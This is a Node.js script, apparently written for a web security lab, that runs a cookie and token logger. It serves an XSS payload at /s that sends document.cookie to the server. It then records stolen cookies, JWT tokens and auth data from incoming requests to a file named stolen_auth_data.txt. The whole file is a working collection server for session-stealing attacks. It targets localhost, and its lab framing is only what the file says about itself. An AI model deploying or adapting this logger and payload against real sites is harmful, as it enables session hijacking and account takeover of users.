#!/usr/bin/env node
/**
 * Cookie/Token Logger for Web Security Lab
 * Receives stolen cookies, JWT tokens, and auth data from XSS payloads.
 * Run: node cookie_logger.js
 */

import http from 'node:http';
import fs from 'node:fs';

const OUTPUT_FILE = 'stolen_auth_data.txt';
const PORT = 8000;

const GIF_1X1 = Buffer.from(
  'GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\x00\x00\x00!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x04\x01\x00;',
  'binary'
);

function log(kind, value, timestamp) {
  const preview = value.length > 80 ? value.slice(0, 80) + '...' : value;
  console.log(`[${timestamp}] ${kind.toUpperCase()} received:`);
  console.log(`  ${preview}\n`);

  fs.appendFileSync(
    OUTPUT_FILE,
    `[${timestamp}] ${kind.toUpperCase()}\n${value}\n\n`,
    'utf8'
  );
}

const STEAL_SCRIPT = `new Image().src='http://localhost:${PORT}/?cookie='+encodeURIComponent(document.cookie)`;

const server = http.createServer((req, res) => {
  const currentUrl = new URL(req.url, `http://localhost:${PORT}`);
  const pathname = currentUrl.pathname;

  if (pathname === '/s') {
    res.writeHead(200, { 'Content-Type': 'application/javascript' });
    res.end(STEAL_SCRIPT);
    return;
  }

  const params = Object.fromEntries(currentUrl.searchParams);
  const timestamp = new Date().toISOString();
  let received = false;

  if (params.cookie) {
    log('cookie', params.cookie, timestamp);
    received = true;
  }

  if (params.token) {
    log('token', decodeURIComponent(params.token), timestamp);
    received = true;
  }

  if (params.data) {
    try {
      const decoded = JSON.parse(decodeURIComponent(params.data));
      log('data', JSON.stringify(decoded, null, 2), timestamp);
    } catch {
      log('data', decodeURIComponent(params.data), timestamp);
    }
    received = true;
  }

  res.writeHead(200, { 'Content-Type': 'image/gif' });
  res.end(GIF_1X1);
});

server.listen(PORT, () => {
  console.log(`Auth data logger running on http://localhost:${PORT}`);
  console.log('Waiting for cookies, tokens, or auth data...\n');
});
